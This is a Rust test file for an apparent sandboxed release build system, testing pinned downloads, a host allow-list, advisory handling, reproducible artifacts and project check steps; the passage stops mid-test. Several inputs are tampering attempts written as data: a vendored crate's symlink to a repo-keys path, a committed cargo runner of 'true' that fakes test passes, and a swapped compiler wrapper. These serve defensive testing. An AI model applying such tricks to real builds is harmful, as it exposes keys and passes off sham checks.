use super::*;

fn gz(dir: &Path, data: &[u8]) -> PathBuf {
    let raw = dir.join("f");
    std::fs::write(&raw, data).unwrap();
    assert!(std::process::Command::new("/usr/bin/gzip").args(["-kn"]).arg(&raw).status().unwrap().success());
    dir.join("f.gz")
}

fn sha(b: &[u8]) -> String {
    Sha256::digest(b).iter().map(|x| format!("{x:02x}")).collect()
}

#[test]
fn a_gzip_download_is_unpacked_only_to_its_pinned_bytes() {
    let t = tempfile::tempdir().unwrap();
    let g = gz(t.path(), b"icu extension bytes");
    let dest = t.path().join("out");
    assert!(gunzip_checked(&g, &dest, &"0".repeat(64), 1 << 20).unwrap_err().to_string().contains("but the release pins"));
    assert!(!dest.exists() && !t.path().join("out.part").exists(), "nothing is left behind");
    gunzip_checked(&g, &dest, &sha(b"icu extension bytes"), 1 << 20).unwrap();
    assert_eq!(std::fs::read(&dest).unwrap(), b"icu extension bytes");
    // Capped: a small download that unpacks big is refused.
    let big = gz(&t.path().join("b").tap_mkdir(), &vec![0u8; 3 << 20]);
    assert!(gunzip_checked(&big, &t.path().join("big"), &sha(&vec![0u8; 3 << 20]), 1 << 20).unwrap_err().to_string().contains("more than its cap"));
    assert!(!t.path().join("big").exists());
    // Not gzip at all.
    std::fs::write(t.path().join("bad.gz"), b"plain").unwrap();
    assert!(gunzip_checked(&t.path().join("bad.gz"), &t.path().join("x"), &sha(b""), 1 << 20).is_err());
}

trait TapMkdir {
    fn tap_mkdir(self) -> Self;
}
impl TapMkdir for PathBuf {
    fn tap_mkdir(self) -> Self {
        std::fs::create_dir_all(&self).unwrap();
        self
    }
}

#[test]
fn passing_results_never_crowd_out_the_failure() {
    let mut log = "test result: ok. 3 passed; 0 failed\n".repeat(100);
    log.push_str("thread 'x' (1) panicked at tests/t.rs:9:9:\nboom\ntest result: FAILED. 0 passed; 1 failed\n");
    let s = test_summary(&log);
    assert!(!s.contains("test result: ok") && s.contains("boom") && s.contains("FAILED"), "{s}");
}

#[test]
fn a_failed_test_run_keeps_each_panics_message() {
    let log = "running 2 tests\ntest a ... ok\ntest b ... FAILED\n\nfailures:\n\n---- b stdout ----\n\
                   thread 'b' (913420) panicked at tests/pull.rs:250:20:\ncalled `Result::unwrap()` on an `Err` value: state/mi/lock is locked\n\
                   note: run with `RUST_BACKTRACE=1` environment variable to display a backtrace\n\n\
                   thread 'c' (7) panicked at tests/x.rs:1:1:\nassertion `left == right` failed\n  left: 1\n right: 2\nmore\nfifth line\n\n\
                   test result: FAILED. 1 passed; 1 failed; 0 ignored\n";
    let s = test_summary(log);
    assert!(s.contains("panicked at tests/pull.rs:250:20:\n  called `Result::unwrap()` on an `Err` value: state/mi/lock is locked"), "{s}");
    assert!(!s.contains("RUST_BACKTRACE"), "{s}");
    assert!(s.contains("  assertion `left == right` failed\n    left: 1\n   right: 2\n  more\n"), "{s}");
    assert!(!s.contains("fifth line"), "at most 4 lines of a message: {s}");
    assert!(s.contains("test b ... FAILED") && s.ends_with("test result: FAILED. 1 passed; 1 failed; 0 ignored"), "{s}");
}

#[test]
fn accepted_advisories_are_read_strictly() {
    let today = "2026-10-28";
    let ok = "# shop\n\nRUSTSEC-2026-0367 2027-01-28 zip 6: a build-dependency of libduckdb-sys only\nRUSTSEC-2024-0436 2026-10-28 paste: unmaintained, compile time only\n";
    let a = parse_accepted(ok, today).unwrap();
    assert_eq!(a.iter().map(|x| x.id.as_str()).collect::<Vec<_>>(), ["RUSTSEC-2026-0367", "RUSTSEC-2024-0436"]);
    assert_eq!(a[0].reason, "zip 6: a build-dependency of libduckdb-sys only");
    assert_eq!(a[1].review_by, today, "due today still counts");
    for (text, want) in [
        ("RUSTSEC-2026-0367 2026-10-27 late", "due for review by 2026-10-27"),
        ("RUSTSEC-2026-367 2027-01-01 short id", "not an advisory id"),
        ("GHSA-xxxx 2027-01-01 other kind", "not an advisory id"),
        ("RUSTSEC-2026-0367 2027-13-01 bad month", "no review-by date"),
        ("RUSTSEC-2026-0367 next-year why", "no review-by date"),
        ("RUSTSEC-2026-0367 2027-01-01", "no reason"),
        ("RUSTSEC-2026-0367 2027-01-01 a\u{1b}[31m", "no reason"),
        ("RUSTSEC-2026-0367 2027-01-01 a\nRUSTSEC-2026-0367 2027-01-01 b", "listed twice"),
    ] {
        let e = format!("{:#}", parse_accepted(text, today).unwrap_err());
        assert!(e.contains(want), "{text}: {e}");
    }
    assert!(format!("{:#}", parse_accepted("x\nRUSTSEC-1 2027-01-01 y", today).unwrap_err()).contains("line 1"), "names the line");
}

#[test]
fn the_owners_policy_gains_only_the_accepted_ignores() {
    let policy = "# owner\n[advisories]\nyanked = \"allow\"\n\n[bans]\nmultiple-versions = \"allow\"\n";
    let m = policy_with_ignores(policy, &["RUSTSEC-2026-0367".into(), "RUSTSEC-2024-0436".into()]).unwrap();
    assert_eq!(m, "# owner\n[advisories]\nignore = [\n    \"RUSTSEC-2026-0367\",\n    \"RUSTSEC-2024-0436\",\n]\nyanked = \"allow\"\n\n[bans]\nmultiple-versions = \"allow\"\n");
    for bad in ["[bans]\n", "[advisories]\nignore = []\n", "[advisories]\n[advisories]\n"] {
        assert!(policy_with_ignores(bad, &["RUSTSEC-2026-0367".into()]).is_err(), "{bad}");
    }
}

#[test]
fn an_accepted_advisory_cargo_deny_no_longer_meets_is_named_stale() {
    // cargo-deny 0.20.2's own words (the build host, 28 Oct), for a policy from policy_with_ignores.
    let log = "warning[advisory-not-detected]: advisory was not encountered\n  ┌─ /services/greenshank/disk/builds/16-x/work/out/cargo-home/deny.toml:4:6\n  │\n4 │     \"RUSTSEC-2024-0436\",\n  │      ━━━━━━━━━━━━━━━━━ no crate matched advisory criteria\n\nadvisories ok\n";
    assert_eq!(stale_advisories(log), ["RUSTSEC-2024-0436"]);
    assert!(stale_advisories("advisories ok\n").is_empty());
}

#[test]
fn a_link_in_any_crates_source_refuses_the_build() {
    use std::os::unix::fs::symlink;
    let t = tempfile::tempdir().unwrap();
    let src = t.path().join("registry/src");
    let run = |p: &Path| {
        let argv = vendor_links_argv(p);
        let out = Command::new(&argv[0]).args(&argv[1..]).output().unwrap();
        (out.status.success(), String::from_utf8_lossy(&out.stdout).into_owned())
    };
    assert!(run(&src).0, "no registry yet: nothing to refuse");
    std::fs::create_dir_all(src.join("index/fnv-1.0.7")).unwrap();
    std::fs::write(src.join("index/fnv-1.0.7/lib.rs"), "x").unwrap();
    assert!(run(&src).0);
    symlink("/services/greenshank/repo-keys/mon", src.join("index/fnv-1.0.7/key")).unwrap();
    let (ok, out) = run(&src);
    assert!(!ok && out.contains("holds a link") && out.contains("fnv-1.0.7/key"), "{out}");
}

#[test]
fn vendoring_leaves_every_file_readable_and_follows_no_link() {
    use std::os::unix::fs::{PermissionsExt, symlink};
    let t = tempfile::tempdir().unwrap();
    let (vendor, outside) = (t.path().join("vendor"), t.path().join("outside"));
    std::fs::create_dir_all(vendor.join("fnv-1.0.7/sub")).unwrap();
    std::fs::write(&outside, "x").unwrap();
    std::fs::set_permissions(&outside, std::fs::Permissions::from_mode(0o600)).unwrap();
    for (f, m) in [("fnv-1.0.7/.travis.yml", 0o640), ("fnv-1.0.7/sub/run.sh", 0o750), ("fnv-1.0.7/lib.rs", 0o666)] {
        std::fs::write(vendor.join(f), "x").unwrap();
        std::fs::set_permissions(vendor.join(f), std::fs::Permissions::from_mode(m)).unwrap();
    }
    std::fs::set_permissions(vendor.join("fnv-1.0.7/sub"), std::fs::Permissions::from_mode(0o700)).unwrap();
    symlink(&outside, vendor.join("fnv-1.0.7/link")).unwrap();
    let argv = vendor_modes_argv(&vendor);
    assert!(Command::new(&argv[0]).args(&argv[1..]).status().unwrap().success());
    let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o7777;
    assert_eq!(mode(&vendor.join("fnv-1.0.7/.travis.yml")), 0o644);
    assert_eq!(mode(&vendor.join("fnv-1.0.7/sub/run.sh")), 0o755);
    assert_eq!(mode(&vendor.join("fnv-1.0.7/lib.rs")), 0o644, "no one but the owner may write");
    assert_eq!(mode(&vendor.join("fnv-1.0.7/sub")), 0o755);
    assert_eq!(mode(&outside), 0o600, "a link inside vendor/ is not followed");
}

fn git_cmd(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@t")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@t")
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}");
    String::from_utf8(out.stdout).unwrap().trim().to_string()
}

/// A tiny binary crate with a deploy/ folder and a [release] section, committed.
fn repo(root: &Path) -> (PathBuf, String) {
    let r = root.join("hello");
    std::fs::create_dir_all(r.join("src")).unwrap();
    std::fs::create_dir_all(r.join("deploy")).unwrap();
    std::fs::write(r.join("Cargo.toml"), "[workspace]\n[package]\nname = \"hello\"\nversion = \"0.1.0\"\nedition = \"2024\"\n").unwrap();
    // A build-time path that would leak the build folder without remapping.
    std::fs::write(r.join("src/main.rs"), "fn main() { println!(\"{}\", file!()); }\n").unwrap();
    std::fs::write(r.join("deploy/health.sh"), "echo ok\n").unwrap();
    std::fs::write(r.join("gshank.toml"), "[release]\nbinaries = [\"hello\"]\n").unwrap();
    std::fs::write(r.join(".gitignore"), "target\n").unwrap();
    assert!(Command::new("cargo").arg("generate-lockfile").current_dir(&r).status().unwrap().success());
    git_cmd(&r, &["init", "-q", "-b", "main"]);
    git_cmd(&r, &["add", "-A"]);
    git_cmd(&r, &["commit", "-q", "-m", "v1"]);
    let c = git_cmd(&r, &["rev-parse", "HEAD"]);
    (r, c)
}

/// The toolchain building these tests (cargo names itself at compile time), so they need
/// no `rustup`, which a sandboxed check doesn't have.
pub(crate) fn toolchain() -> PathBuf {
    PathBuf::from(env!("CARGO")).parent().unwrap().to_path_buf()
}

fn dirs(root: &Path) -> Dirs {
    let d = Dirs {
        mirrors: root.join("mirrors"),
        builds: root.join("builds"),
        steps: root.join("steps"),
        results: root.join("results"),
        cargo_home: root.join("cargo"),
        toolchain: toolchain(),
        artifacts: root.join("artifacts"),
        deny: None,
        nextest: None,
        fetch_hosts: vec![],
        fetch_max_mb: 200,
        fetch_keys: std::collections::BTreeMap::new(),
        repo_keys: None,
        zigbuild: None,
        zig: None,
        xwin: None,
        xwin_cache: None,
        win_zig: None,
    };
    for p in [&d.mirrors, &d.builds, &d.steps, &d.cargo_home, &d.artifacts] {
        std::fs::create_dir_all(p).unwrap();
    }
    d
}

#[test]
fn a_refused_url_never_reaches_the_network() {
    // A listener that proves nothing was connected: if the policy let a request through,
    // it would land on this socket.
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    l.set_nonblocking(true).unwrap();
    let addr = l.local_addr().unwrap();
    let t = tempfile::tempdir().unwrap();
    let dest = t.path().join("x.bin");
    let deadline = Instant::now() + std::time::Duration::from_secs(2);
    let sha = "0".repeat(64);

    // An IP literal: refused by the policy, before any connection (the listener is not
    // even on port 443, so a fetch that skipped the policy could never have used it).
    let e = fetch_file(&format!("https://{addr}/x"), &[], &sha, &dest, 1_000_000, deadline, 1).err().unwrap();
    assert!(e.to_string().contains("443") || e.to_string().contains("IP"), "{e}");
    // The same IP with the default port: refused as an IP, before any connection.
    let e = fetch_file("https://127.0.0.1/x", &[], &sha, &dest, 1_000_000, deadline, 1).err().unwrap();
    assert!(e.to_string().contains("IP"), "{e}");
    // localhost: refused by the policy, before any connection.
    let e = fetch_file("https://localhost/x", &[], &sha, &dest, 1_000_000, deadline, 1).err().unwrap();
    assert!(e.to_string().contains("localhost"), "{e}");
    // A host that is not on the list: refused, before any connection.
    let e = fetch_file("https://unlisted.example/x", &["other.example".to_string()], &sha, &dest, 1_000_000, deadline, 1).err().unwrap();
    assert!(e.to_string().contains("not in the server's fetch hosts"), "{e}");

    // Nothing connected: the listener is still empty.
    std::thread::sleep(std::time::Duration::from_millis(100));
    assert!(l.accept().is_err(), "a refused URL must not open a connection");
}

#[test]
fn a_release_build_end_to_end_is_reproducible() {
    let t = tempfile::tempdir().unwrap();
    let (repo, commit) = repo(t.path());
    let d = dirs(t.path());
    let url = repo.display().to_string();
    let mut lines = vec![];
    let a = release_build(&Direct, &d, 1, "hello", &url, &commit, "v1", &TestSettings::default(), |l| lines.push(l.to_string())).unwrap_or_else(|e| panic!("{e:#}\n{lines:?}"));
    assert!(d.artifacts.join(format!("{}.tar.zst", a.artifact.trim_start_matches("blake3:"))).exists());
    assert!(a.glibc.is_some());
    assert!(a.toolchain.contains("rustc "), "{}", a.toolchain);
    assert_eq!(std::fs::read_dir(&d.builds).unwrap().count(), 0, "build folders cleaned up");
    // Every step's folder kept, out of the jobs' reach, and each verdict counted in turn.
    let tags: Vec<_> = std::fs::read_dir(&d.steps).unwrap().map(|e| e.unwrap().file_name()).collect();
    assert_eq!(tags.len(), 1, "{tags:?}");
    let steps = std::fs::read_dir(d.steps.join(&tags[0])).unwrap().count();
    let verdicts = std::fs::read_to_string(d.results.join(&tags[0])).unwrap();
    assert_eq!(verdicts.lines().count(), steps, "one verdict line per step: {verdicts}");
    assert!(steps >= 10 && d.steps.join(&tags[0]).join("package/artifact.tar.zst").is_file(), "{steps}");

    // A second build of the same commit, in different folders, gives the same bytes.
    let b = release_build(&Direct, &d, 2, "hello", &url, &commit, "v2", &TestSettings::default(), |_| {}).unwrap();
    assert_eq!(a.artifact, b.artifact);
}

#[test]
fn only_commits_on_a_branch_or_tag_are_built() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    // A commit that exists in the repo but on no branch or tag (like a pull request ref).
    git_cmd(&repo, &["checkout", "-q", "--detach"]);
    std::fs::write(repo.join("stray"), "x").unwrap();
    git_cmd(&repo, &["add", "stray"]);
    git_cmd(&repo, &["commit", "-q", "-m", "stray"]);
    let stray = git_cmd(&repo, &["rev-parse", "HEAD"]);
    git_cmd(&repo, &["update-ref", "refs/pull/1/head", &stray]);
    let d = dirs(t.path());
    let e = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &stray, "v1", &TestSettings::default(), |_| {}).err().unwrap();
    assert!(format!("{e:#}").contains("not on any branch or tag"), "{e:#}");
}

#[test]
fn a_release_that_fetches_fails_cleanly_when_the_server_allows_no_hosts() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let sha = "a".repeat(64);
    std::fs::write(
        repo.join("gshank.toml"),
        format!("[release]\nbinaries = [\"hello\"]\n\n[[release.fetch]]\nurl = \"https://github.com/o/r/file.json\"\nsha256 = \"{sha}\"\nto = \"etc/file.json\"\n"),
    )
    .unwrap();
    git_cmd(&repo, &["commit", "-qam", "fetch"]);
    let commit = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path()); // fetch_hosts empty: nothing is allowed to be fetched.
    let e = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &commit, "v1", &TestSettings::default(), |_| {}).err().unwrap();
    let msg = format!("{e:#}");
    assert!(msg.contains("no fetch hosts"), "{msg}");
    assert!(msg.contains("fetch_hosts in the build host's settings (build-host.toml)"), "{msg}");
}

/// Commit `src` as the repo's src/main.rs and return the new commit.
fn with_tests(repo: &Path, src: &str) -> String {
    std::fs::write(repo.join("src/main.rs"), src).unwrap();
    git_cmd(repo, &["commit", "-qam", "tests"]);
    git_cmd(repo, &["rev-parse", "HEAD"])
}

/// (path, bytes) of every file in a stored artifact.
fn files_of(d: &Dirs, artifact: &str) -> Vec<(String, Vec<u8>)> {
    let bytes = std::fs::read(d.artifacts.join(format!("{}.tar.zst", artifact.trim_start_matches("blake3:")))).unwrap();
    let mut ar = tar::Archive::new(zstd::Decoder::new(&bytes[..]).unwrap());
    ar.entries()
        .unwrap()
        .map(|e| {
            let mut e = e.unwrap();
            let p = e.path().unwrap().display().to_string();
            let mut v = vec![];
            e.read_to_end(&mut v).unwrap();
            (p, v)
        })
        .collect()
}

#[test]
fn a_build_records_what_defines_passing() {
    use sha2::{Digest, Sha256};
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let toml = "[build]\nsteps = [{ fmt = \"check\" }, { run = \"bash scripts/check.sh --all\" }, { run = \"tools/gone.py\" }]\n\n[release]\nbinaries = [\"hello\"]\n";
    std::fs::write(repo.join("gshank.toml"), toml).unwrap();
    std::fs::create_dir_all(repo.join("scripts")).unwrap();
    std::fs::write(repo.join("scripts/check.sh"), "exit 0\n").unwrap();
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "checks"]);
    let c1 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    let url = repo.display().to_string();
    let a = release_build(&Direct, &d, 1, "hello", &url, &c1, "v1", &TestSettings::default(), |_| {}).unwrap();
    let steps = gshank_core::Config::parse(toml).unwrap().steps;
    let sha = |b: &[u8]| Sha256::digest(b).iter().map(|x| format!("{x:02x}")).collect::<String>();
    let want = gshank_core::check_fingerprint(
        &gshank_core::steps_hash(&steps),
        &[("scripts/check.sh".into(), format!("file {}", sha(b"exit 0\n"))), ("tools/gone.py".into(), "absent".into())],
    );
    assert_eq!(a.check_fp.as_deref(), Some(want.as_str()));
    // The script's body is part of it: `exit 0` in place of a real check is a new fingerprint.
    std::fs::write(repo.join("scripts/check.sh"), "true\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "weaker"]);
    let c2 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let b = release_build(&Direct, &d, 2, "hello", &url, &c2, "v2", &TestSettings::default(), |_| {}).unwrap();
    assert!(b.check_fp.is_some() && b.check_fp != a.check_fp, "{:?} {:?}", a.check_fp, b.check_fp);
    // A script reached through a link: its target could change unseen, so no fingerprint.
    std::fs::rename(repo.join("scripts/check.sh"), repo.join("scripts/real.sh")).unwrap();
    std::os::unix::fs::symlink("real.sh", repo.join("scripts/check.sh")).unwrap();
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "linked"]);
    let c3 = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let l = release_build(&Direct, &d, 3, "hello", &url, &c3, "v3", &TestSettings::default(), |_| {}).unwrap();
    assert_eq!(l.check_fp, None);
}

#[test]
fn a_release_build_runs_the_projects_own_checks() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let toml = r#"[build]
steps = [
  { run = "test \"$GSHANK_RELEASE\" = v1 && test -f gshank.toml" },
  { run = "exit 3" },
  { run = "echo changed > shipped.txt" },
  { test = "nextest" },
  { deny = "check" },
  { run = "sleep 30", timeout = 1 },
  { cargo = "check" },
  { test = "nextest", env = { OWN_TEST = "1" } },
  { test = "nextest", args = ["--profile", "ci"] },
  { run = "true", env = { RUSTC_WRAPPER = "/bin/false" } },
  { run = "true", timeout = 7200 },
  { run = "true", env = { RUSTFLAGS = "-D warnings" } },
  { run = """
echo a\
""" },
  { run = "cargo metadata --format-version 1 --locked >/dev/null" },
]

[release]
binaries = ["hello"]
include = ["shipped.txt"]
"#;
    std::fs::write(repo.join("gshank.toml"), toml).unwrap();
    std::fs::write(repo.join("shipped.txt"), "as committed\n").unwrap();
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "own checks"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let d = dirs(t.path());
    // A failing or refused check doesn't fail the build: it is recorded, and the release asks.
    let b = release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).unwrap();
    let got: Vec<(String, String)> = b.checks.clone().unwrap().into_iter().map(|r| (r.step, r.result)).collect();
    let res = |i: usize| got[i].1.as_str();
    assert_eq!(got.len(), 14, "{got:?}");
    assert_eq!([res(0), res(1), res(2)], ["passed", "failed", "passed"], "{got:?}");
    assert!(res(3).starts_with("covered: ") && res(3).contains("not debug"), "{got:?}");
    assert!(res(4).starts_with("not run: ") && res(4).contains("no cargo deny"), "{got:?}");
    assert_eq!(res(5), "timed out", "{got:?}");
    assert_eq!(res(6), "passed", "cargo check, offline with the vendored crates: {got:?}");
    // The env needs the tests run again: a debug cargo test, with it set.
    assert_eq!(res(7), "passed", "{got:?}");
    assert!(res(8).starts_with("not run: ") && res(8).contains("no cargo-nextest"), "{got:?}");
    assert!(res(9).starts_with("not run: ") && res(9).contains("RUSTC_WRAPPER"), "{got:?}");
    assert!(res(10).starts_with("not run: ") && res(10).contains("3600"), "{got:?}");
    assert_eq!(res(11), "passed", "{got:?}");
    // A command over lines is recorded on one.
    assert!(!got[12].0.chars().any(char::is_control) && res(12) == "passed", "{got:?}");
    // A run step's own cargo sees the vendored crates through CARGO_HOME.
    assert_eq!(res(13), "passed", "{got:?}");
    // A check runs in its own copy: what it writes never ships.
    let shipped = files_of(&d, &b.artifact).into_iter().find(|(p, _)| p.ends_with("shipped.txt")).expect("shipped.txt ships");
    assert_eq!(shipped.1, b"as committed\n");
}

/// A stand-in program at `dir/name`, executable.
fn stand_in(dir: &Path, name: &str, text: &str) -> PathBuf {
    use std::os::unix::fs::PermissionsExt;
    std::fs::create_dir_all(dir).unwrap();
    let p = dir.join(name);
    std::fs::write(&p, text).unwrap();
    std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    p
}

/// A release of the `hello` repo with `steps` and `files` committed, built.
fn own_build(t: &Path, d: &Dirs, id: i64, steps: &str, files: &[(&str, &str)]) -> Result<Built> {
    let root = t.join(format!("repo-{id}"));
    std::fs::create_dir_all(&root).unwrap();
    let (repo, _) = self::repo(&root);
    std::fs::write(repo.join("gshank.toml"), format!("[build]\nsteps = [\n{steps}\n]\n\n[release]\nbinaries = [\"hello\"]\ninclude = [\"shipped.txt\"]\n")).unwrap();
    std::fs::write(repo.join("shipped.txt"), "as committed\n").unwrap();
    for (f, text) in files {
        if let Some(dir) = Path::new(f).parent() {
            std::fs::create_dir_all(repo.join(dir)).unwrap();
        }
        std::fs::write(repo.join(f), text).unwrap();
    }
    git_cmd(&repo, &["add", "-A"]);
    git_cmd(&repo, &["commit", "-qm", "own checks"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    release_build(&Direct, d, id, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {})
}

/// Its recorded checks.
fn own_checks(t: &Path, d: &Dirs, id: i64, steps: &str, files: &[(&str, &str)]) -> Vec<(String, String)> {
    own_build(t, d, id, steps, files).unwrap().checks.unwrap().into_iter().map(|r| (r.step, r.result)).collect()
}

/// cargo-deny's stand-in: the fetch makes a database; root's check (with the owner's
/// --config) passes; the project's own must be offline, every member, on the export's
/// manifest, see the copied database and the vendored source, and fails only when its
/// deny.toml says so. It writes into its folder, which must never reach the release.
const DENY_STAND_IN: &str = r#"#!/bin/sh
case " $* " in *" fetch db"*) mkdir -p "$CARGO_HOME/advisory-dbs/db" && echo x > "$CARGO_HOME/advisory-dbs/db/a"; exit 0;; esac
case " $* " in *" --config "*) exit 0;; esac
echo "own deny: $*"
case " $* " in *" --frozen --workspace check "*) ;; *) echo "not offline, or not every member"; exit 5;; esac
case " $* " in *"/export/src/Cargo.toml "*) ;; *) echo "not the export"; exit 4;; esac
test -f "$CARGO_HOME/advisory-dbs/db/a" || { echo "no database"; exit 6; }
grep -q gshank-vendored "$CARGO_HOME/config.toml" || { echo "no vendored source"; exit 7; }
test -f deny.toml || { echo "not in the project's tree"; exit 8; }
grep -q slow deny.toml && sleep 30
echo changed > shipped.txt 2>/dev/null
if grep -q fail deny.toml; then echo "licenses FAILED"; exit 1; fi
echo "advisories ok, bans ok, licenses ok, sources ok"
"#;

fn deny_dirs(t: &Path, program: Option<PathBuf>) -> Dirs {
    let policy = t.join("owner-deny.toml");
    std::fs::write(&policy, "[advisories]\n").unwrap();
    let mut d = dirs(t);
    d.deny = Some((program.unwrap_or_else(|| stand_in(&t.join("bin"), "cargo-deny", DENY_STAND_IN)), policy));
    d
}

/// A `deny` check step runs the project's own cargo deny, offline, on every member of
/// the export (which no check step can write), with this build's copy of the advisory
/// database and the vendored crates; it passes or fails by its deny.toml.
#[test]
fn a_release_build_runs_the_projects_own_cargo_deny() {
    let t = tempfile::tempdir().unwrap();
    let d = deny_dirs(t.path(), None);
    let deny = r#"{ deny = "check" }"#;
    let got = own_checks(t.path(), &d, 1, deny, &[("deny.toml", "# all fine\n")]);
    assert_eq!(got, vec![("cargo deny".to_string(), "passed".to_string())]);
    let got = own_checks(t.path(), &d, 2, deny, &[("deny.toml", "# fail\n")]);
    assert_eq!(got, vec![("cargo deny".to_string(), "failed".to_string())]);
    // No policy of its own: cargo deny's lax defaults would pass it.
    let got = own_checks(t.path(), &d, 3, deny, &[]);
    assert!(got[0].1.starts_with("not run: ") && got[0].1.contains("no deny.toml"), "{got:?}");
    // Too slow.
    let got = own_checks(t.path(), &d, 4, r#"{ deny = "check", timeout = 1 }"#, &[("deny.toml", "# slow\n")]);
    assert_eq!(got[0].1, "timed out", "{got:?}");
    // The program gone: not a pass.
    let d = deny_dirs(t.path(), Some(t.path().join("nowhere/cargo-deny")));
    // Root's own cargo deny runs first with the same program, so the build stops there.
    assert!(own_build(t.path(), &d, 5, deny, &[("deny.toml", "# all fine\n")]).is_err(), "no pass without the program");
}

/// cargo-nextest's stand-in: offline, locked, every member, failing when no test runs, test
/// binaries run as themselves, threads from the build; passes or fails by its profile.
const NEXTEST_STAND_IN: &str = r#"#!/bin/sh
echo "nextest: $*"
[ "$1 $2" = "nextest run" ] || exit 9
for w in --offline --locked --workspace --no-tests=fail 'target.x86_64-unknown-linux-gnu.runner="/usr/bin/env"'; do
  case " $* " in *" $w "*) ;; *) echo "missing $w"; exit 8;; esac
done
case " $* " in *" source.crates-io.replace-with="*) ;; *) exit 6;; esac
[ -n "$NEXTEST_TEST_THREADS" ] || exit 4
echo changed > shipped.txt
case " $* " in *" --profile ci "*) exit 0;; *" --profile bad "*) exit 1;; *" --profile slow "*) sleep 30;; esac
exit 5
"#;

/// A `test = "nextest"` step with args runs through the build host's cargo-nextest,
/// offline, with its args; without one it is recorded `not run`.
#[test]
fn a_release_build_runs_nextest_with_the_steps_args() {
    let t = tempfile::tempdir().unwrap();
    let steps = r#"{ test = "nextest", args = ["--profile", "ci"] },
{ test = "nextest", args = ["--profile", "bad"] },
{ test = "nextest", args = ["--profile", "slow"], timeout = 1 },
{ test = "nextest", args = ["--no-run"] },
{ test = "nextest", args = ["-E", "none()"] },
{ test = "nextest", args = ["--manifest-path", "/elsewhere/Cargo.toml"] }"#;
    let mut d = dirs(t.path());
    let got = own_checks(t.path(), &d, 1, steps, &[]);
    assert!(got[..3].iter().all(|(_, r)| r.starts_with("not run: ") && r.contains("no cargo-nextest")), "{got:?}");
    d.nextest = Some(stand_in(&t.path().join("bin"), "cargo-nextest", NEXTEST_STAND_IN));
    let built = own_build(t.path(), &d, 2, steps, &[]).unwrap();
    let got: Vec<(String, String)> = built.checks.clone().unwrap().into_iter().map(|r| (r.step, r.result)).collect();
    let res: Vec<&str> = got.iter().map(|(_, r)| r.as_str()).collect();
    assert_eq!(res[..3], ["passed", "failed", "timed out"], "{got:?}");
    // Args that would choose what is tested, or where: refused, never run.
    for r in &res[3..] {
        assert!(r.starts_with("not run: ") && r.contains("isn't one a release build runs"), "{got:?}");
    }
    // What the checks wrote never ships.
    let shipped = files_of(&d, &built.artifact).into_iter().find(|(p, _)| p.ends_with("shipped.txt")).expect("shipped.txt ships");
    assert_eq!(shipped.1, b"as committed\n");
    // The program gone: not a pass.
    d.nextest = Some(t.path().join("nowhere/cargo-nextest"));
    let got = own_checks(t.path(), &d, 3, r#"{ test = "nextest", args = ["--profile", "ci"] }"#, &[]);
    assert_eq!(got[0].1, "failed", "{got:?}");
}

/// The same commit builds to the same artifact whether or not its deny and nextest checks ran
/// and wrote files.
#[test]
fn own_deny_and_nextest_checks_leave_the_artifact_as_it_is() {
    let t = tempfile::tempdir().unwrap();
    let steps = r#"{ deny = "check" }, { test = "nextest", args = ["--profile", "ci"] }"#;
    let files = [("deny.toml", "# all fine\n")];
    let mut d = deny_dirs(t.path(), None);
    let a = own_build(t.path(), &d, 1, steps, &files).unwrap();
    d.nextest = Some(stand_in(&t.path().join("bin"), "cargo-nextest", NEXTEST_STAND_IN));
    let b = own_build(t.path(), &d, 2, steps, &files).unwrap();
    let res: Vec<String> = b.checks.unwrap().into_iter().map(|r| r.result).collect();
    assert_eq!(res, ["passed", "passed"]);
    assert_eq!(a.artifact, b.artifact);
}

/// Where's the real cargo-nextest, if this machine has one (the build host's, or the user's).
fn real_nextest() -> Option<PathBuf> {
    ["/services/greenshank/bin/cargo-nextest"]
        .into_iter()
        .map(PathBuf::from)
        .chain(std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".cargo/bin/cargo-nextest")))
        .find(|p| p.is_file())
}

/// With the real cargo and nextest: a test binary "run" by a committed runner,
/// or a filter that leaves nothing to run, never records a pass; the release's own tests
/// don't take the runner either.
#[test]
fn a_committed_runner_or_an_empty_filter_never_passes() {
    let Some(nextest) = real_nextest() else {
        eprintln!("skipped: no cargo-nextest here");
        return;
    };
    let t = tempfile::tempdir().unwrap();
    let mut d = dirs(t.path());
    d.nextest = Some(nextest);
    let runner = ("./.cargo/config.toml", "[target.x86_64-unknown-linux-gnu]\nrunner = \"true\"\n[target.'cfg(all())']\nrunner = \"true\"\n");
    // A test that fails only in the check step (its env), so the release's own tests pass.
    let main = ("src/main.rs", "fn main() {}\n#[test]\nfn checked() { assert!(std::env::var(\"OWN_CHECK\").is_err()); }\n");
    let step = r#"{ test = "nextest", args = ["--profile", "default"], env = { OWN_CHECK = "1" } }"#;
